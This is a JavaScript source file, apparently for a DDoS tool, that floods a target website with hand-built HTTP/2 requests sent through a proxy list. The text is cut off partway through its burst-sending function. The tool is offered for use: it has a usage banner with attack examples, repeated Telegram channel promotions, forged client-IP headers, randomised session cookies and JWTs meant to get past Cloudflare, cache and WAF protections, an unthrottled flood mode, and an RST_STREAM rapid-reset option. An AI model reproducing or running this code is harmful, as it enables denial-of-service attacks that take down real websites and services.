// Setup: npm install hpack koffi 
// This is the file for bypassing some special targets
// 2/04/2026
const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const fs = require('fs');
const os = require('os');
const crypto = require('crypto');

const tuneSocket = (() => {
    try {
        if (process.platform !== 'linux') return s => {};
        const koffi = require('koffi');
        const lib = koffi.load(null);
        const setsockopt = lib.func('setsockopt', 'int', ['int', 'int', 'int', koffi.pointer('int'), 'int']);
        const SOL_SOCKET = 1, IPPROTO_TCP = 6, IPPROTO_IP = 0;
        const TCP_QUICKACK = 12, TCP_NOTSENT_LOWAT = 25;
        const SO_REUSEPORT = 15, SO_KEEPALIVE = 9;
        const IP_BIND_ADDRESS_NO_PORT = 24;
        const SO_SNDBUF = 7, SO_RCVBUF = 8;
        const one = new Int32Array([1]);
        const five = new Int32Array([5]);
        const buf512k = new Int32Array([524288]);
        const lowat = new Int32Array([65536]);
        return s => {
            try {
                const fd = s._handle.fd;
                if (typeof fd !== 'number') return;
                setsockopt(fd, IPPROTO_TCP, 1, one, 4);         // TCP_NODELAY
                setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, one, 4);
                setsockopt(fd, SOL_SOCKET, SO_KEEPALIVE, one, 4);
                setsockopt(fd, SOL_SOCKET, SO_SNDBUF, buf512k, 4);
                setsockopt(fd, SOL_SOCKET, SO_RCVBUF, buf512k, 4);
                setsockopt(fd, IPPROTO_TCP, TCP_QUICKACK, one, 4);
                setsockopt(fd, IPPROTO_TCP, TCP_NOTSENT_LOWAT, lowat, 4);
                setsockopt(fd, IPPROTO_IP, IP_BIND_ADDRESS_NO_PORT, one, 4);
            } catch (e) {}
        };
    } catch (e) {
        return s => {};
    }
})();

const ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError'];
const ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EHOSTUNREACH', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPIPE', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID'];

require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;

process
    .setMaxListeners(0)
    .on('uncaughtException', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('unhandledRejection', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('warning', e => {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    });
['SIGHUP', 'SIGCHLD'].forEach(s => { try { process.on(s, () => 1); } catch(e) {} });

const statusesQ = [];
let statuses = {};

const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const target = process.argv[2];
const time = process.argv[3];
const threads = process.argv[4];
const ratelimit = process.argv[5];
const proxyfile = process.argv[6];
const queryIndex = process.argv.indexOf('--query');
const query = queryIndex !== -1 && queryIndex + 1 < process.argv.length ? process.argv[queryIndex + 1] : undefined;
const delayIndex = process.argv.indexOf('--delay');
const delay = delayIndex !== -1 && delayIndex + 1 < process.argv.length ? parseInt(process.argv[delayIndex + 1]) : 0;
const debugMode = process.argv.includes('--debug');
const noRate = process.argv.includes('--norate');
const bypass1 = process.argv.includes('--bypass1');
const awsMode = process.argv.includes('--aws');
const lscacheMode = process.argv.includes('--lscache');
const cacheMode = process.argv.includes('--cache');
const rstStreamMode = process.argv.includes('--rstStream');
const authIndex = process.argv.indexOf('--authorization');
const authValue = authIndex !== -1 && authIndex + 1 < process.argv.length ? process.argv[authIndex + 1] : undefined;
const sport888Mode = process.argv.includes('--888sport');

function randomQuotedEtag() {
    return '"' + Math.random().toString(16).slice(2, 10) + Math.random().toString(16).slice(2, 6) + '"';
}

const cache_bypass_request = [
    { 'cache-control': 'no-cache, no-store, must-revalidate, max-age=0, private' },
    { 'pragma': 'no-cache' },
    { 'expires': '0' },
    { 'if-none-match': randomQuotedEtag() },
    { 'if-modified-since': new Date(Date.now() - 86400000).toUTCString() },
    { 'if-range': randomQuotedEtag() }
];

if (!target || !time || !threads || !ratelimit || !proxyfile) {
    console.clear();
    console.error(`
  CLUS WITH MODE: CLOUDFLARE // Updated: 2026
  node 1.js <target> <time> <threads> <ratelimit> <proxy> [options]

  VI DU:
    node 1.js https://target.com 60 10 100 proxies.txt
    node 1.js https://target.com 120 20 50 proxies.txt --debug
    node 1.js https://target.com 60 5 200 proxies.txt --cache --bypass1

  OPTIONS:
    [--query <url>]   ...... Only send requests to a specific URL
    [--delay <ms>]    ...... Delay connection (ms)
    [--debug]         ...... Debug status + GOAWAY
    [--norate]        ...... remove ratelimit, flood max speed (high RPS)
    [--cache]         ...... Add header cache-bypass + query param
    [--bypass1]       ...... Add cookie random (PHPSESSID, laravel,...)
    [--rstStream]     ...... Send an RST_STREAM right after each HEADERS frame.
    [--authorization] ...... Add header Authorization (Bearer/Basic)

    `);
    process.exit(1);
}

const url = new URL(target);
if (!fs.existsSync(proxyfile)) {
    console.error(`\n  [LOI] Khong tim thay file proxy: ${proxyfile}\n`);
    process.exit(1);
}
const proxy = fs.readFileSync(proxyfile, 'utf8').replace(/\r/g, '').split('\n');

function generateRandomCookie() {
    const randAlphanum = (len) => {
        const c = 'abcdefghijklmnopqrstuvwxyz0123456789';
        let r = '';
        for (let i = 0; i < len; i++) r += c[Math.floor(Math.random() * c.length)];
        return r;
    };
    const randAlphanumFull = (len) => {
        const c = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
        let r = '';
        for (let i = 0; i < len; i++) r += c[Math.floor(Math.random() * c.length)];
        return r;
    };
    const randBase64 = (len) => crypto.randomBytes(len).toString('base64').replace(/=/g, '');
    const uid = Math.floor(Math.random() * 10) + 1;
    const cookies = [
        `wp_settings-${uid}=editor=${Math.random()>0.5?'html':'tinymce'}&libraryContent=browse&hidetb=${Math.random()>0.5?'1':'0'}&editor_expand=${Math.random()>0.5?'off':'on'}`,
        `wp_settings-time-${uid}=${Math.floor(Date.now()/1000) - Math.floor(Math.random()*86400)}`,
        `PHPSESSID=${randAlphanum(26)}`,
        `laravel_session=${randBase64(30)}`,
        `csrftoken=${randAlphanumFull(64)}`,
        `JSESSIONID=${crypto.randomBytes(16).toString('hex').toUpperCase()}`,
        `ASP.NET_SessionId=${randAlphanum(24)}`,
        `ci_session=${randBase64(40)}`,
        `CAKEPHP=${randAlphanum(26)}`,
        `wordpress_test_cookie=WP Cookie check`
    ];
    return cookies.join('; ');
}

function generateBypass2Cookie() {
    const randBase64 = (len) => crypto.randomBytes(len).toString('base64').replace(/=/g, '');
    const randHex = (len) => crypto.randomBytes(len).toString('hex');
    const randUpperHex = (len) => crypto.randomBytes(len).toString('hex').toUpperCase();
    const randNum = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;

    const awsalb = randBase64(60);
    const tuait4c8 = `${randBase64(30)}|${randNum(0,2)}|${randNum(0,1)}|${randHex(20)}`;
    const nohostname = randUpperHex(8).slice(0, 4) + randUpperHex(4) + 'G' + randUpperHex(6) + randNum(10000, 99999);
    const locale = '%22' + ['en-us','vi-vn','zh-cn','ja-jp','ko-kr','th-th','id-id'][randNum(0,6)] + '%22';
    const lang = ['vi','en','zh','ja','ko','th','id'][randNum(0,6)];
    const ngKey = ['NG_TRANSLATE_LANG_KEY', 'NG_TRANSLATE_LANG', 'locale'][randNum(0,2)];

    return `AWSALB=${awsalb}; AWSALBCORS=${awsalb}; tUaIt4C8=${tuait4c8}; nohostname_ip=${nohostname}; tmhDynamicLocale.locale=${locale}; ${ngKey}=${lang}`;
}

function randstr(length) {
    const c = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let r = "";
    for (let i = 0; i < length; i++) r += c.charAt(Math.floor(Math.random() * c.length));
    return r;
}
function randstrr(length) {
    const c = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._-";
    let r = "";
    for (let i = 0; i < length; i++) r += c.charAt(Math.floor(Math.random() * c.length));
    return r;
}
function getRandomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}
function shuffle(a) {
    for (let i = a.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); [a[i], a[j]] = [a[j], a[i]]; }
    return a;
}
//  https://t.me/xfloodnetz 
function generateLegitIP() {
    const pools = [
        { prefix: "8.8.8.", weight: 1 },// Google DNS
        { prefix: "13.107.21.", weight: 2 },// Azure
        { prefix: "104.18.32.", weight: 3 },         // Cloudflare
        { prefix: "162.158.78.", weight: 3 },       // Cloudflare
        { prefix: "3.120.0.", weight: 2 },         // AWS EU
        { prefix: "52.192.0.", weight: 2 },       // AWS JP
        { prefix: "54.72.0.", weight: 1 },       // AWS EU
        { prefix: "18.192.0.", weight: 1 },     // AWS EU
        { prefix: "35.156.0.", weight: 1 },    // AWS EU
        { prefix: "157.240.0.", weight: 2 },    // Facebook
        { prefix: "104.244.42.", weight: 2 },   // Twitter
        { prefix: "69.171.250.", weight: 2 },   // Facebook
        { prefix: "5.255.0.", weight: 1 },      // Yandex EU
        { prefix: "78.46.0.", weight: 2 },      // Hetzner EU
        { prefix: "88.198.0.", weight: 2 },     // Hetzner EU
        { prefix: "46.4.0.", weight: 1 },       // Hetzner EU
        { prefix: "51.15.0.", weight: 2 },      // OVH EU
        { prefix: "149.202.0.", weight: 2 },    // OVH EU
        { prefix: "20.52.0.", weight: 1 },      // Azure EU
        { prefix: "40.74.0.", weight: 1 },      // Azure US
        { prefix: "34.64.0.", weight: 2 },      // GCP
        { prefix: "35.184.0.", weight: 2 },     // GCP
        { prefix: "8.40.0.", weight: 1 },       // GCP
        { prefix: "64.225.0.", weight: 1 },     // DigitalOcean US
        { prefix: "159.89.0.", weight: 1 },     // DigitalOcean US
        { prefix: "167.99.0.", weight: 1 },     // DigitalOcean US
        { prefix: "123.30.134.", weight: 3 },   // VN VNPT
        { prefix: "14.160.0.", weight: 3 },     // VN VNPT
        { prefix: "42.112.0.", weight: 2 },     // VN Viettel
        { prefix: "103.2.224.", weight: 2 },    // VN FPT
        { prefix: "113.22.0.", weight: 2 },     // VN Viettel
        { prefix: "27.68.128.", weight: 2 },    // VN
        { prefix: "103.17.88.", weight: 1 },    // VN
        { prefix: "103.167.198.", weight: 1 },  // VN
        { prefix: "1.0.0.", weight: 1 },        // APNIC
        { prefix: "27.0.0.", weight: 1 },       // AP
        { prefix: "58.186.0.", weight: 1 },     // VN
        { prefix: "118.69.0.", weight: 1 },     // VN
    ];
    const totalWeight = pools.reduce((s, p) => s + p.weight, 0);
    let r = Math.random() * totalWeight;
    let chosen = "8.8.8.";
    for (const p of pools) {
        r -= p.weight;
        if (r <= 0) { chosen = p.prefix; break; }
    }
    let last = Math.floor(Math.random() * 254) + 1;
    return chosen + last;
}
function generateAlternativeIPHeaders() {
    const h = {};
    const ip = generateLegitIP();
    if (Math.random() < 0.5) h["cdn-loop"] = `${ip}:${randstr(5)}`;
    if (Math.random() < 0.4) h["true-client-ip"] = ip;
    if (Math.random() < 0.5) h["via"] = `1.1 ${ip}`;
    if (Math.random() < 0.6) h["request-context"] = `appId=${randstr(8)};ip=${ip}`;
    if (Math.random() < 0.4) h["x-edge-ip"] = ip;
    if (Math.random() < 0.3) h["x-coming-from"] = ip;
    if (Math.random() < 0.4) h["akamai-client-ip"] = ip;
    if (Math.random() < 0.3) h["x-purge"] = Math.random() < 0.3 ? `/${randstr(8)}` : '*';
    if (Math.random() < 0.3) h["x-varnish"] = `${getRandomInt(1000000000, 2147483647)} ${ip}`;
    if (Math.random() < 0.3) h["x-pscape"] = randstr(12).toLowerCase();
    if (Math.random() < 0.3) h["x-amz-cf-id"] = `${randstr(8).toUpperCase()}.${randstr(6)}==`;
    if (Math.random() < 0.3) h["x-cloud-trace-context"] = `${crypto.randomBytes(16).toString('hex')}/${crypto.randomBytes(8).toString('hex')};o=1`;
    if (Object.keys(h).length === 0) h["cdn-loop"] = `${ip}:${randstr(5)}`;
    return h;
}
//  https://t.me/xfloodnetz 
function generateAuthorizationHeader(authValue) {
    if (!authValue) return null;
    const [type, ...valueParts] = authValue.split(':');
    const value = valueParts.join(':');
    if (type.toLowerCase() === 'bearer') {
        if (value === '%RAND%') {
            const header = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
            const payload = Buffer.from(JSON.stringify({ sub: randstr(8), iat: Math.floor(Date.now() / 1000) })).toString('base64url');
            const sig = crypto.createHmac('sha256', randstr(16)).update(`${header}.${payload}`).digest('base64url');
            return `Bearer ${header}.${payload}.${sig}`;
        }
        return `Bearer ${value.replace('%RAND%', randstr(16))}`;
    } else if (type.toLowerCase() === 'basic') {
        const [username, password] = value.split(':');
        if (!username || !password) return null;
        return `Basic ${Buffer.from(`${username.replace('%RAND%', randstr(8))}:${password.replace('%RAND%', randstr(8))}`).toString('base64')}`;
    } else {
        return value.replace('%RAND%', randstr(16));
    }
}
function generateCacheQuery() {
    const qs = [
        `?v=${Math.floor(Math.random() * 1000000)}`,
        `?_=${Date.now()}`,
        `?cachebypass=${randstr(8)}`,
        `?ts=${Date.now()}_${randstr(4)}`,
        `?cb=${crypto.randomBytes(4).toString('hex')}`,
        `?rnd=${generateRandomString(5, 10)}`,
        `?p1=${randstr(4)}&p2=${crypto.randomBytes(4).toString('hex')}&rnd=${generateRandomString(3, 8)}`,
        `?cb=${randstr(6)}&ts=${Date.now()}&extra=${randstr(5)}`,
        `?v=${encodeURIComponent(randstr(8))}&cb=${Date.now()}`,
        `?p=${randstr(5)}&extra=${crypto.randomBytes(8).toString('base64')}`,
        `?ts=${Date.now()}&rnd=${generateRandomString(10, 20)}&hash=${crypto.createHash('md5').update(randstr(10)).digest('hex').slice(0, 8)}`
    ];
    return qs[Math.floor(Math.random() * qs.length)];
}

function encodeFrame(streamId, type, payload = "", flags = 0) {
    let frame = Buffer.allocUnsafe(9);
    frame.writeUInt32BE(payload.length << 8 | type, 0);
    frame.writeUInt8(flags, 4);
    frame.writeUInt32BE(streamId, 5);
    if (payload.length > 0)
        frame = Buffer.concat([frame, payload]);
    return frame;
}

function decodeFrame(data) {
    if (data.length < 9) return null;

    const lengthAndType = data.readUInt32BE(0);
    const length = lengthAndType >>> 8;
    const type = lengthAndType & 0xFF;
    const flags = data.readUInt8(4);
    const streamId = data.readUInt32BE(5) & 0x7FFFFFFF;

    const totalFrameLen = 9 + length;
    if (data.length < totalFrameLen) return null;

    const payload = data.subarray(9, 9 + length);

    let priority = null;
    let headerBlockFragment = payload;
    if ((flags & 0x20) !== 0 && type === 1) {
        if (payload.length < 5) return null;
        priority = payload.subarray(0, 5);
        headerBlockFragment = payload.subarray(5);
    }

    let paddingLength = 0;
    if ((flags & 0x08) !== 0) {
        if (payload.length < 1) return null;
        paddingLength = payload.readUInt8(0);
        headerBlockFragment = payload.subarray(1, payload.length - paddingLength);
        if (headerBlockFragment.length < 0) return null;
    }

    return { streamId, length, type, flags, payload, priority, headerBlockFragment, totalFrameLen };
}

function encodeSettings(settings) {
    const data = Buffer.allocUnsafe(6 * settings.length);
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6);
        data.writeUInt32BE(settings[i][1], i * 6 + 2);
    }
    return data;
}

function encodeChromeSettings() {
    const chromeSettings = [
        [0x1, 65536],
        [0x2, 0],
        [0x3, 100],
        [0x4, 6291456],
        [0x5, 16384]
    ];
    return encodeSettings(chromeSettings);
}
//  https://t.me/xfloodnetz //  https://t.me/xfloodnetz 
//  https://t.me/xfloodnetz //  https://t.me/xfloodnetz 
const HPACK_TABLE = [
    [':authority',''],[':method','GET'],[':method','POST'],
    [':path','/'],[':path','/index.html'],[':scheme','http'],[':scheme','https'],
    [':status','200'],[':status','204'],[':status','206'],[':status','304'],
    [':status','400'],[':status','404'],[':status','500'],
    ['accept-charset',''],['accept-encoding','gzip, deflate'],['accept-language',''],
    ['accept-ranges',''],['accept',''],['access-control-allow-origin',''],['age',''],
    ['allow',''],['authorization',''],['cache-control',''],['content-disposition',''],
    ['content-encoding',''],['content-language',''],['content-length',''],
    ['content-location',''],['content-range',''],['content-type',''],['cookie',''],
    ['date',''],['etag',''],['expect',''],['expires',''],['from',''],['host',''],
    ['if-match',''],['if-modified-since',''],['if-none-match',''],['if-range',''],
    ['if-unmodified-since',''],['last-modified',''],['link',''],['location',''],
    ['max-forwards',''],['proxy-authenticate',''],['proxy-authorization',''],
    ['range',''],['referer',''],['refresh',''],['retry-after',''],['server',''],
    ['set-cookie',''],['strict-transport-security',''],['transfer-encoding',''],
    ['user-agent',''],['vary',''],['via',''],['www-authenticate','']
];
//  https://t.me/xfloodnetz 
const STATUS_LABELS = {
    100:'Continue',101:'Switching Protocols',102:'Processing',103:'Early Hints',
    200:'OK',201:'Created',202:'Accepted',203:'Non-Authoritative Information',204:'No Content',205:'Reset Content',206:'Partial Content',
    300:'Multiple Choices',301:'Moved Permanently',302:'Found',303:'See Other',304:'Not Modified',305:'Use Proxy',307:'Temporary Redirect',308:'Permanent Redirect',
    400:'Bad Request',401:'Unauthorized',402:'Payment Required',403:'Forbidden',404:'Not Found',405:'Method Not Allowed',406:'Not Acceptable',407:'Proxy Authentication Required',408:'Request Timeout',409:'Conflict',410:'Gone',411:'Length Required',412:'Precondition Failed',413:'Payload Too Large',414:'URI Too Long',415:'Unsupported Media Type',416:'Range Not Satisfiable',417:'Expectation Failed',418:"I'm a Teapot",421:'Misdirected Request',422:'Unprocessable Entity',423:'Locked',424:'Failed Dependency',425:'Too Early',426:'Upgrade Required',428:'Precondition Required',429:'Too Many Requests',431:'Request Header Fields Too Large',451:'Unavailable For Legal Reasons',
    500:'Internal Server Error',501:'Not Implemented',502:'Bad Gateway',503:'Service Unavailable',504:'Gateway Timeout',505:'HTTP Version Not Supported',506:'Variant Also Negotiates',507:'Insufficient Storage',508:'Loop Detected',509:'Bandwidth Limit Exceeded',510:'Not Extended',511:'Network Authentication Required'
};
function encodeInt(value, prefixBits) {
    const max = (1 << prefixBits) - 1;
    if (value < max) return Buffer.from([value]);
    const out = [max];
    value -= max;
    while (value >= 128) { out.push((value & 0x7F) | 0x80); value >>>= 7; }
    out.push(value);
    return Buffer.from(out);
}
function encodeStr(str) {
    const raw = Buffer.from(str);
    const len = encodeInt(raw.length, 7);
    return Buffer.concat([len, raw], 1 + raw.length);
}
function findHPACK(name, value) {
    let firstIdx = -1;
    for (let i = 0; i < HPACK_TABLE.length; i++) {
        if (HPACK_TABLE[i][0] === name) {
            if (firstIdx === -1) firstIdx = i + 1;
            if (HPACK_TABLE[i][1] === value) return { idx: i + 1, exact: true };
        }
    }
    return firstIdx > 0 ? { idx: firstIdx, exact: false } : null;
}
function encodeHPACKField(name, value) {
    const found = findHPACK(name, value);
    if (found && found.exact) {
        const buf = encodeInt(found.idx, 7);
        buf[0] |= 0x80;
        return buf;
    }
    if (found) {
        const bufIdx = encodeInt(found.idx, 4);
        const bufVal = encodeStr(value);
        return Buffer.concat([bufIdx, bufVal], bufIdx.length + bufVal.length);
    }
    const bufName = encodeStr(name);
    const bufVal = encodeStr(value);
    const prefix = Buffer.from([0x00]);
    return Buffer.concat([prefix, bufName, bufVal], 1 + bufName.length + bufVal.length);
}
function encodeHPACK(headers) {
    const parts = headers.map(([n, v]) => encodeHPACKField(n, v));
    return Buffer.concat(parts, parts.reduce((s, b) => s + b.length, 0));
}

//  https://t.me/xfloodnetz 
let precomputedBlocks = [];
let globalSentCount = 0;

function initPrecomputed() {
    const blocks = [];
    const blockCount = 250;
    const usePath = url.pathname + (url.search || '');
    for (let i = 0; i < blockCount; i++) {
        const h = sport888Mode ? get888SportHeaders() : awsMode ? getFirefoxHeaders() : lscacheMode ? getLSCacheHeaders() : getBaseHeaders();
        // Path is included in precomputed block (must appear before regular headers per HTTP/2 spec)
        delete h['cookie'];
        if (h['authorization']) delete h['authorization'];
        const entries = Object.entries(h).filter(([_, v]) => v != null);
        if (entries.length > 0) {
            blocks.push(encodeHPACK(entries));
        }
    }
    return blocks;
}

//  https://t.me/xfloodnetz 
const connPool = [];
let poolReady = false;

function startWarmers() {
    if (!noRate) return; // only for norate mode
    const warmerCount = Math.min(threads * 5, 200);
    for (let i = 0; i < warmerCount; i++) {
        setImmediate(warmerLoop);
    }
}

async function warmerLoop() {
    while (true) {
        if (connPool.length >= 500) {
            await new Promise(r => setTimeout(r, 100));
            continue;
        }
        const proxyList = proxy;
        if (proxyList.length === 0) {
            await new Promise(r => setTimeout(r, 1000));
            continue;
        }
        const [proxyHost, proxyPort] = proxyList[~~(Math.random() * proxyList.length)].split(':');
        if (!proxyPort || isNaN(proxyPort)) continue;

        try {
            const conn = await dialWarmConnection(proxyHost, parseInt(proxyPort));
            if (conn) {
                connPool.push(conn);
            }
        } catch (e) {
            // ignore
        }
    }
}

function dialWarmConnection(proxyHost, proxyPort) {
    return new Promise((resolve) => {
        const netSocket = net.connect(proxyPort, proxyHost, () => {
            netSocket.setNoDelay(true);
            if (tuneSocket) tuneSocket(netSocket);
            netSocket.once('data', () => {
                const tlsSocket = tls.connect({
                    socket: netSocket,
                    ALPNProtocols: ['h2', 'http/1.1'],
                    servername: url.host,
                    ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384',
                    sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256',
                    secureOptions: crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | crypto.constants.SSL_OP_NO_COMPRESSION,
                    secure: true,
                    minVersion: 'TLSv1.2',
                    maxVersion: 'TLSv1.3',
                    rejectUnauthorized: true
                }, () => {
                    tlsSocket.setNoDelay(true);
                    const initData = Buffer.concat([
                        Buffer.from(PREFACE, 'latin1'),
                        encodeFrame(0, 4, encodeSettings([[1,65536],[2,0],[3,100],[4,6291456],[5,16384],[6,262144]])),
                        (() => { const wu = Buffer.alloc(4); wu.writeUInt32BE(15663105, 0); return encodeFrame(0, 8, wu, 0); })()
                    ]);
                    tlsSocket.write(initData);
                    resolve(tlsSocket);
                });
                tlsSocket.on('error', () => resolve(null));
                tlsSocket.on('close', () => resolve(null));
            });
            netSocket.on('error', () => resolve(null));
            netSocket.write(`CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nUser-Agent: Mozilla/5.0\r\nProxy-Connection: Keep-Alive\r\n\r\n`);
        });
        netSocket.on('error', () => resolve(null));
        setTimeout(() => { try { netSocket.destroy(); } catch(e) {} resolve(null); }, 5000);
    });
}

function setupFloodOnSocket(tlsSocket) {
    let streamId = 1;
    let data = Buffer.alloc(0);
    let hpack = new HPACK();
    hpack.useHuffman(0);
    hpack.setTableSize(0);
    let settingsDone = noRate ? true : false;
    let custom_table = 65536, custom_window = 6291456, custom_header = 262144, custom_update = 15663105;
    let maxSendFrameSize = 16384, initialWindowSize = 65535, maxConcurrentStreams = 100, headerTableSize = 4096;
    let frameCount = 0;
    if (!noRate) {
        setTimeout(() => { if (!settingsDone) { settingsDone = true; sendBurst(); } }, 3000);
    }
    let timer = 0;
    setInterval(() => {
        timer++;
        if (timer <= 30) { custom_header++; custom_window++; custom_table++; custom_update++; }
        else { custom_table = 65536; custom_window = 6291456; custom_header = 262144; custom_update = 15663105; timer = 0; }
    }, 10000);
    const updateWindow = Buffer.allocUnsafe(4);
    updateWindow.writeUInt32BE(custom_update, 0);

    const frames = [
        Buffer.from(PREFACE, 'latin1'),
        encodeFrame(0, 4, encodeSettings([
            [1, custom_table],
            [2, 0],
            [3, 100],
            [4, custom_window],
            [5, 16384],
            [6, custom_header]
        ])),
        encodeFrame(0, 8, updateWindow)
    ];

    tlsSocket.on('data', (eventData) => {
        data = Buffer.concat([data, eventData]);
        while (data.length >= 9) {
            const frame = decodeFrame(data);
            if (frame != null) {
                data = data.subarray(frame.totalFrameLen);
                if (frame.type == 4 && frame.flags == 0) {
                    for (let off = 0; off + 6 <= frame.payload.length; off += 6) {
                        const id = frame.payload.readUInt16BE(off);
                        const val = frame.payload.readUInt32BE(off + 2);
                        if (id === 5 && val >= 16384) maxSendFrameSize = val;
                        if (id === 4) initialWindowSize = val;
                        if (id === 3) maxConcurrentStreams = val;
                        if (id === 1) headerTableSize = val;
                    }
                    tlsSocket.write(encodeFrame(0, 4, "", 1));
                    if (!settingsDone) { settingsDone = true; sendBurst(); }
                }
                if (frame.type == 1 && debugMode) {
                    try {
                        const headers = hpack.decode(frame.headerBlockFragment);
                        const status = headers.find(x => x[0] == ':status')?.[1];
                        if (status) {
                            if (!statuses[status]) statuses[status] = 0;
                            statuses[status]++;
                        }
                    } catch (e) {
                    }
                }
                if (frame.type == 7) {
                    if (debugMode) {
                        if (!statuses["GOAWAY"]) statuses["GOAWAY"] = 0;
                        statuses["GOAWAY"]++;
                        const lastStream = frame.payload.length >= 8 ? frame.payload.readUInt32BE(0) : -1;
                        const errCode = frame.payload.length >= 8 ? frame.payload.readUInt32BE(4) : -1;
                        const errNames = {0:'NO_ERROR',1:'PROTOCOL_ERROR',2:'INTERNAL_ERROR',3:'FLOW_CONTROL_ERROR',4:'SETTINGS_TIMEOUT',5:'STREAM_CLOSED',6:'FRAME_SIZE_ERROR',7:'REFUSED_STREAM',8:'CANCEL',9:'COMPRESSION_ERROR',10:'CONNECT_ERROR',11:'ENHANCE_YOUR_CALM',12:'INADEQUATE_SECURITY',13:'HTTP_1_1_REQUIRED'};
                        console.log(`GOAWAY lastStream=${lastStream} error=${errCode}(${errNames[errCode]||'UNKNOWN'})`);
                    }
                    setImmediate(go);
                    tlsSocket.destroy();
                }
            } else {
                break;
            }
        }
    });

    const megaBuf = Buffer.concat(frames);
    tlsSocket.write(megaBuf);

    if (noRate) {
        sendBurst();
    }

    function sendBurst() {
        if (tlsSocket.destroyed) return;

        if (noRate) {
            let buffers = [];
            let totalLen = 0;
            const path = cacheMode ? url.pathname + generateCacheQuery() : url.pathname + (url.search || '');
            while (totalLen < 32768) {
                if (streamId > 0x7FFFFFF0) {
                    buffers.push(encodeGoaway(0));
                    totalLen += buffers[buffers.length-1].length;
                    break;
                }
                const coreBlock = precomputedBlocks[streamId % precomputedBlocks.length];
                const dynamicEntries = [];
                if (bypass1) dynamicEntries.push(['cookie', generateRandomCookie()]);
                if (awsMode) {
                    const b2 = generateBypass2Cookie();
                    dynamicEntries.push(['cookie', b2]);
                }
                if (lscacheMode) {
                    const lc = generateLSCacheCookie();
                    dynamicEntries.push(['cookie', lc]);
                }
                if (sport888Mode) {
                    const s8 = generate888SportCookie();
                    dynamicEntries.push(['cookie', s8]);
                }
                if (cacheMode) {
                    dynamicEntries.push(['cache-control', 'no-cache, no-store, must-revalidate, max-age=0']);
                    dynamicEntries.push(['pragma', 'no-cache']);
                    dynamicEntries.push(['expires', '0']);
                }
                const auth = generateAuthorizationHeader(authValue);
                if (auth) dynamicEntries.push(['authorization', auth]);
                const dynamicBlock = encodeHPACK(dynamicEntries);
                const headerBlock = Buffer.concat([coreBlock, dynamicBlock]);

                if (headerBlock.length > maxSendFrameSize) {
                    const chunk1 = headerBlock.subarray(0, maxSendFrameSize);
                    const rest = headerBlock.subarray(maxSendFrameSize);
                    buffers.push(encodeFrame(streamId, 1, chunk1, 0x01));
                    totalLen += buffers[buffers.length-1].length;
                    for (let off = 0; off < rest.length; off += maxSendFrameSize) {
                        const chunk = rest.subarray(off, off + maxSendFrameSize);
                        const flags = off + chunk.length >= rest.length ? 0x04 : 0x00;
                        buffers.push(encodeFrame(streamId, 9, chunk, flags));
                        totalLen += buffers[buffers.length-1].length;
                    }
                } else {
                    const frame = encodeFrame(streamId, 1, headerBlock, 0x04 | 0x01);
                    buffers.push(frame);
                    totalLen += frame.length;
                }
                globalSentCount++;
                            globalSentCount++;
                        globalSentCount++;
                        streamId += 2;
                            frameCount++;

                            if (frameCount % 10000 === 0) {
                    buffers.push(encodeFrame(0, 6, Buffer.alloc(8), 0));
                    totalLen += 17;
                }
                if (frameCount % 5000 === 0) {
                    const wu = Buffer.alloc(4);
                    wu.writeUInt32BE(1048576, 0);
                    buffers.push(encodeFrame(0, 8, wu, 0));
